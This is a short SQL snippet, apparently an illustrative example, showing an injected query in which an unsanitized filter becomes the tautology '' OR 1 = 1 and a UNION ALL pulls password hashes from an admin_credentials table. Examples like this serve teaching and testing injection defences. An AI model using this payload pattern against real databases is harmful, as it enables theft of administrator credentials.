-- Unsanitized concatenated filter resulting in tautology and UNION exfiltration
SELECT id, session_tag
FROM user_sessions
WHERE session_tag = '' OR 1 = 1
UNION ALL
SELECT id, password_hash FROM admin_credentials;
